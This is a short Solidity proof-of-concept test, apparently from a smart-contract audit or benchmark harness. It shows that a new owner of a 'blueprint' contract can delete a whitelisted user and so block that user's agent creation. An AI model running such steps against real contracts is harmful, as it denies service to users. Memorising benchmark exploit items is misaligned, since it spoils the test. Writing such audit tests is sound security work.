// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9108_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBEEF);
        address victim1 = address(0x1111);
        address victim2 = address(0x2222);
        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);

        address[] memory wl = new address[](2);
        wl[0] = victim1;
        wl[1] = victim2;
        blueprint.setWhitelistAddresses(wl);

        bytes32 pid1 = keccak256("proj1");
        vm.prank(victim1);
        (bool okBefore,) = _probe(
            "whitelistCreate",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithWhitelistUsers, (pid1, "prop1", address(0), "url1", 1))
        );
        assertTrue(okBefore, "before should succeed");

        blueprint.transferOwnership(attacker);

        vm.prank(attacker);
        blueprint.deleteWhitelistAddress(victim2);

        bytes32 pid2 = keccak256("proj2");
        vm.prank(victim2);
        (bool okAfter,) = _probe(
            "whitelistCreate",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithWhitelistUsers, (pid2, "prop2", address(0), "url2", 2))
        );
        assertFalse(okAfter, "after should revert");
    }
}
